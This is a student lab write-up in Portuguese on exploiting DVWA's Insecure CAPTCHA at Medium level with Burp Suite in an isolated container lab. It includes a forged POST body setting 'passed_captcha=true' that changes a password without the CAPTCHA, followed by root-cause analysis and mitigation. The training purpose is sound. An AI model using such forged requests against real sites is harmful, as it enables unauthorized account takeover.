<a name="insecure-captcha-dvwa"></a>
# Exploração de Insecure CAPTCHA (DVWA) — Nível Medium, via Burp Suite

**Disciplina:** Segurança da Informação — UFRN/IMD

**Professor:** Ramon Fontes

**Aluno:** Nathan Martes Passos de Oliveira

**Atividade:** Exploitation and Post-Exploitation (Capítulo 6) - DVWA

**Imagem do alvo:** `nmpo/xss-attack-fixed:v1` (`ramonfontes/xss_attack` + certificados TLS corrigidos + reCAPTCHA configurado)

**Imagem do atacante:** `nmpo/seguranca-web:v1` (`ramonfontes/seguranca` + Burp Suite Community instalado)

---

## Summary

Este documento descreve, de forma reproduzível, a análise e exploração da
vulnerabilidade **Insecure CAPTCHA** do DVWA no nível **Medium**, usando o
**Burp Suite** como proxy de interceptação — tanto para a descoberta dos
artefatos da aplicação quanto para a exploração em si.

O diferencial desta demonstração é que ela reproduz **o fluxo legítimo completo**
(resolvendo o CAPTCHA de verdade, até confirmar a troca de senha) e, a partir da
observação real desse fluxo no Burp, identifica o artefato (`passed_captcha`) que
permite o bypass — sem nunca precisar recorrer a *View Source*. Isso exigiu
corrigir dois problemas de infraestrutura do próprio laboratório (detalhados na
seção 7), sem os quais o fluxo legítimo nunca chegaria à etapa 2.

## Disclaimer

Esta atividade deve ser realizada exclusivamente dentro da topologia virtual
isolada (Containernet), contra a imagem Docker intencionalmente vulnerável
fornecida para fins didáticos. As técnicas aqui descritas não devem ser usadas
contra sistemas de terceiros sem autorização explícita — isso poderá configurar
crime de acordo com a legislação vigente (Lei 12.737/2012).

## Table of Contents

---

- [1. A vulnerabilidade Insecure CAPTCHA](#conceito)
- [2. Script de topologia](#topologia)
- [3. Execução do ambiente](#execucao)
- [4. Correções de infraestrutura aplicadas às imagens](#correcoes)
- [5. Configuração do Burp Suite como proxy](#burp-setup)
- [6. Acesso inicial ao DVWA](#acesso)
- [7. Descoberta do parâmetro `step` via Burp](#descoberta)
- [8. Fluxo legítimo completo (Medium)](#fluxo-legitimo)
- [9. O bypass — autorização decidida pelo cliente](#bypass)
- [10. Causa raiz e mitigação](#causa-raiz)
- [11. Observação: ausência de token anti-CSRF](#csrf)
- [12. Nota sobre as chaves de teste do reCAPTCHA](#chaves-teste)

---

<a name="conceito"></a>
## 1. A vulnerabilidade Insecure CAPTCHA

O módulo protege uma **troca de senha** com CAPTCHA (reCAPTCHA do Google),
implementada em **duas etapas HTTP independentes**:

1. **Step 1:** o usuário informa a nova senha e resolve o CAPTCHA. Se o servidor
   validar o CAPTCHA com sucesso, ele devolve um segundo formulário, já com um
   campo oculto `passed_captcha` marcado como `true`.
2. **Step 2:** o servidor grava a nova senha, mas a única verificação que faz é
   checar se o campo `passed_captcha` veio preenchido no `POST` — **não existe
   nenhum estado guardado do lado do servidor** (sessão) confirmando que a etapa 1
   realmente aconteceu.

Como cada requisição PHP é processada de forma isolada, essa "etapa 2" nada mais
é que uma requisição comum, cujo formato é inteiramente conhecido depois de
observar uma única execução legítima. Nada impede que o cliente a envie
diretamente, com o campo que quiser.

<a name="topologia"></a>
## 2. Script de topologia

```python
#!/usr/bin/python
import os

from containernet.net import Containernet
from containernet.cli import CLI
from containernet.term import makeTerm
from mininet.log import info, setLogLevel


def topology():
    """Create a network."""
    DISPLAY_ID = 0
    net = Containernet(ipBase='10.200.0.0/24')

    os.system('sudo xhost +local:docker')
    os.system('export DISPLAY=:{}'.format(DISPLAY_ID))

    info("*** Creating nodes\n")
    s1 = net.addSwitch('s1', failMode="standalone")

    webserver1 = net.addDocker(
        'webserver',
        dimage="nmpo/xss-attack-fixed:v1",  # ramonfontes/xss_attack + TLS + reCAPTCHA configurados
        cpu_shares=20,
        volumes=['/tmp/.X11-unix:/tmp/.X11-unix:rw'],
        environment={'DISPLAY': ":{}".format(DISPLAY_ID)},
        mac='00:00:00:00:00:01'
    )

    chuck1 = net.addDocker(
        'chuck',
        dimage="nmpo/seguranca-web:v1",  # ramonfontes/seguranca + Burp Suite Community
        cpu_shares=20,
        volumes=['/tmp/.X11-unix:/tmp/.X11-unix:rw'],
        environment={'DISPLAY': ":{}".format(DISPLAY_ID)},
        mac='00:00:00:00:00:02'
    )

    info("*** Creating Links\n")
    net.addLink(s1, webserver1)
    net.addLink(s1, chuck1)

    info("*** Starting network\n")
    net.build()
    s1.start([])

    webserver1.cmd("echo '10.200.0.1 webserver' > /etc/hosts")
    chuck1.cmd("echo '10.200.0.1 mysite.com' > /etc/hosts")
    makeTerm(webserver1, cmd="bash -c './main.sh'")

    info("*** Running CLI\n")
    CLI(net)

    info("*** Stopping network\n")
    net.stop()


if __name__ == '__main__':
    setLogLevel('info')
    topology()
```

<a name="execucao"></a>
## 3. Execução do ambiente

```bash
docker pull nmpo/xss-attack-fixed:v1
docker pull nmpo/seguranca-web:v1
sudo mn -c
sudo python3 lab-captcha.py
```

<a name="correcoes"></a>
## 4. Correções de infraestrutura aplicadas às imagens

As imagens originais do DVWA (`ramonfontes/xss_attack`) e do atacante
(`ramonfontes/seguranca`) precisaram de três ajustes para que o fluxo **legítimo**
do CAPTCHA pudesse ser demonstrado de ponta a ponta — sem eles, a etapa 2 nunca
seria alcançável de forma genuína. Esses ajustes já estão incorporados nas
imagens finais (`nmpo/xss-attack-fixed:v1` e `nmpo/seguranca-web:v1`), mas o
raciocínio de cada um é relevante para a apresentação.

### 4.1. Chaves de teste do reCAPTCHA

Sem chaves configuradas, o DVWA nem renderiza o formulário (erro
`reCAPTCHA API key missing from config file`). Foram usadas as chaves de teste
públicas do Google, em `/var/www/html/config/config.inc.php`:

```php
$_DVWA[ 'recaptcha_public_key' ]  = '6LeIxAcTAAAAAJcZVRqyHh71UMIEGNQ_MXjiZKhI';
$_DVWA[ 'recaptcha_private_key' ] = '6LeIxAcTAAAAAGG-vFI1TnRWxMZNFuojJ4WifJWe';
```

> Essas são as chaves documentadas pelo próprio Google para testes automatizados
> — ver seção 12 para a ressalva importante sobre o que isso significa para a
> demonstração.

### 4.2. Certificados TLS desatualizados no `webserver`

A imagem `ramonfontes/xss_attack` roda **Debian Stretch** (EOL desde 2022), cujo
pacote `ca-certificates` nunca foi populado (confirmado via
`ls /etc/ssl/certs/`, que só continha um certificado autoassinado de placeholder).
Toda vez que o PHP tentava validar o CAPTCHA junto ao Google
(`file_get_contents("https://www.google.com/recaptcha/api/siteverify")`), a
conexão TLS falhava:

```
error:1416F086:SSL routines:tls_process_server_certificate:certificate verify failed
```

A conectividade de rede em si **não era o problema** (`ping`/DNS funcionavam
normalmente) — era especificamente a cadeia de certificados raiz desatualizada,
impedindo o PHP de confiar no certificado do Google. A correção foi copiar um
bundle de CAs atual (`cacert.pem`, mantido pelo projeto cURL em sincronia com a
Mozilla) para os dois caminhos que esse OpenSSL poderia estar usando como
padrão:

```bash
$ sudo docker cp cacert.pem mn.webserver:/etc/ssl/certs/ca-certificates.crt
$ sudo docker cp cacert.pem mn.webserver:/usr/lib/ssl/cert.pem
```

### 4.3. Burp Suite instalado no `chuck`

```bash
chuck# wget -O burpsuite_community.sh "https://portswigger.net/burp/releases/download?product=community&type=Linux"
chuck# chmod +x burpsuite_community.sh
chuck# ./burpsuite_community.sh -q
```

### 4.4. Persistência via `docker commit`

Containers do Containernet são recriados do zero a cada execução da topologia.
Para que as correções acima não se perdessem, cada container ajustado foi
congelado numa nova imagem:

```bash
$ sudo docker commit mn.webserver nmpo/xss-attack-fixed:v1
$ sudo docker commit mn.chuck nmpo/seguranca-web:v1
$ sudo docker push nmpo/xss-attack-fixed:v1
$ sudo docker push nmpo/seguranca-web:v1
```

<a name="burp-setup"></a>
## 5. Configuração do Burp Suite como proxy

No xterm do Chuck:

```bash
chuck# burp &
```

**Tela inicial:** Temporary project → Use Burp defaults → Start Burp.

**Configurar o Firefox** (☰ → Settings → Network Settings → Settings...):

- **Manual proxy configuration**
- **HTTP Proxy**: `127.0.0.1`, porta `8080`
- **HTTPS Proxy**: deixar **em branco** (sem endereço nem porta)

> Importante: não marcar "Also use this proxy for HTTPS" nem preencher o campo
> separado "HTTPS Proxy". O widget do reCAPTCHA é carregado pelo navegador
> diretamente do Google via HTTPS — se esse tráfego também for roteado pelo Burp
> sem o certificado CA dele instalado no Firefox, a conexão falha por certificado
> não confiável e o widget simplesmente não aparece.

**Ajuste necessário no Burp** (Settings → Network → HTTP → "Status 100 response
handling"): marque **"Remove 100 Continue headers"**. O Apache dessa imagem não
responde corretamente ao header `Expect: 100-continue` que o Burp inclui por
padrão em requisições POST, o que trava a conexão sem resposta
("No response received from remote server"). Removendo esse header, a
requisição vai de uma vez só, como vai quando se acessa sem proxy.

> Essa opção é uma configuração de **projeto** do Burp — some ao abrir um novo
> "Temporary project". Pode ser promovida a configuração global clicando na
> etiqueta "Project setting" ao lado da opção e trocando o escopo, para não
> precisar reconfigurar a cada sessão.

Deixe **Proxy → Intercept** em **"Intercept is off"** — toda a navegação é
revisada depois, passivamente, pelo **HTTP History**.

<a name="acesso"></a>
## 6. Acesso inicial ao DVWA

```bash
chuck# firefox http://mysite.com/vulnerabilities/captcha/ &
```

- Login: **admin / password**
- **Create / Reset Database** (se solicitado) e login novamente
- **DVWA Security** → selecione **Medium**

<a name="descoberta"></a>
## 7. Descoberta do parâmetro `step` via Burp

No **Proxy → HTTP History**, clique na requisição `GET /vulnerabilities/captcha/`
→ aba **Response**. Já na carga inicial da página, antes de qualquer envio:

```html
<input type="hidden" name="step" value="1" />
```

Esse é o primeiro artefato observado: a própria página já revela que a troca de
senha é dividida em etapas numeradas.

<a name="fluxo-legitimo"></a>
## 8. Fluxo legítimo completo (Medium)

**8.1.** Preencha **New password** / **Confirm new password**, marque o
checkbox **"I'm not a robot"** (espere validar) e clique **Change**.

No **HTTP History**, essa requisição aparece como `POST`, corpo:
```
step=1&password_new=...&password_conf=...&g-recaptcha-response=<token longo>&Change=Change
```

**8.2.** Clique nessa requisição → aba **Response**. A página retorna:

```html
<pre><br />You passed the CAPTCHA! Click the button to confirm your changes.<br /></pre>
<form action="#" method="POST">
    <input type="hidden" name="step" value="2" />
    <input type="hidden" name="password_new" value="..." />
    <input type="hidden" name="password_conf" value="..." />
    <input type="hidden" name="passed_captcha" value="true" />
    <input type="submit" name="Change" value="Change" />
</form>
```

Esse é o segundo artefato — `passed_captcha=true` — observado **organicamente**,
vindo da resposta real do servidor, sem suposição.

**8.3.** Clique no botão **"Change"** dessa tela. No **HTTP History**, surge a
requisição `POST` com `step=2` e `passed_captcha=true`. **Resposta:**

```
Password Changed.
```

Isso confirma o funcionamento esperado: a senha só muda na etapa 2, e só quando
`passed_captcha` vem marcado como verdadeiro.

<a name="bypass"></a>
## 9. O bypass — autorização decidida pelo cliente

A pergunta natural a partir do passo 8: quem decide se `passed_captcha` vale
`true`, no momento de enviar a etapa 2? **O cliente.** Testamos isso direto no
Repeater, sem nunca passar pela etapa 1.

**9.1. Sem o campo** (prova de que existe uma checagem):

Em qualquer requisição do histórico → **Send to Repeater** → editar o corpo:
```
step=2&password_new=hacked&password_conf=hacked&Change=Change
```
**Send.** Resposta:
```
You have not passed the CAPTCHA.
```

**9.2. Com o campo forjado** (o bypass):
```
step=2&password_new=hacked&password_conf=hacked&passed_captcha=true&Change=Change
```
**Send.** Resposta:
```
Password Changed.
```

A senha mudou sem que o CAPTCHA tivesse sido resolvido nessa requisição — nunca
clicamos no checkbox, nunca geramos um `g-recaptcha-response`. O servidor aceitou
porque nunca verificou, do lado dele, se a etapa 1 realmente aconteceu; ele só
olhou para um campo que o próprio cliente declarou.

<a name="causa-raiz"></a>
## 10. Causa raiz e mitigação

### Causa raiz

A ação sensível (gravar a nova senha) é autorizada por um dado — `passed_captcha`
— que trafega no corpo da requisição, **controlado inteiramente pelo cliente**,
em vez de um estado mantido pelo servidor.

### Mitigação

A correção é mover essa decisão para dentro do servidor: ao validar o CAPTCHA
com sucesso na etapa 1, guardar isso na **sessão** (`$_SESSION['captcha'] = true`)
em vez de devolver um campo de formulário. Na etapa 2, checar
`$_SESSION['captcha']` em vez de `$_POST['passed_captcha']`. Como o cliente não
tem como escrever na sessão do servidor, o bypass deixa de funcionar.

<a name="csrf"></a>
## 11. Observação: ausência de token anti-CSRF

Nas requisições capturadas (seções 7–9), não há nenhum campo equivalente a um
`user_token`. O token anti-CSRF é um valor aleatório gerado pelo servidor a cada
carregamento do formulário e guardado na sessão; no envio, o servidor compara o
token recebido com o armazenado, rejeitando requisições que não o contenham.

Sem esse token, o formulário de troca de senha também fica exposto a CSRF — um
atacante poderia trocar a senha da vítima só induzindo-a a visitar uma página
armadilhada, sem precisar nem do Burp.

<a name="chaves-teste"></a>
## 12. Nota sobre as chaves de teste do reCAPTCHA

As chaves usadas (seção 4.1) são documentadas pelo próprio Google como
**"will always pass validation"** — sempre retornam sucesso na verificação,
independente do valor de `g-recaptcha-response` enviado (até mesmo vazio). É por
isso que o widget exibe o aviso "This reCAPTCHA is for testing purposes only".

Isso significa que o fluxo da seção 8 demonstra corretamente a **mecânica** de
`step`/`passed_captcha`, mas não testa a robustez do CAPTCHA em si — qualquer
submissão da etapa 1 seria aceita por essas chaves, marcada ou não. A correção
de TLS (seção 4.2) era necessária e está correta — sem ela a requisição nem
chegava ao Google —, mas a validação em si, com essas chaves, é garantida por
desenho. A vulnerabilidade real (seção 9) está em como o servidor trata o
*resultado* dessa validação depois, não na força do CAPTCHA.

## Referências

- DVWA — Damn Vulnerable Web Application: https://github.com/digininja/DVWA
- OWASP — Testing for CAPTCHA (OWASP-AT-012)
- OWASP — Cross-Site Request Forgery (CSRF)
- OWASP — Broken Access Control / Client-Side Enforcement of Server-Side Security (CWE-602)
- Google reCAPTCHA — Test keys FAQ: https://developers.google.com/recaptcha/docs/faq
- PortSwigger — Burp Suite Community Edition
- Capítulo 6 — *Exploitation and Post-Exploitation* (material da disciplina)
- Imagens Docker: `nmpo/xss-attack-fixed:v1`, `nmpo/seguranca-web:v1`
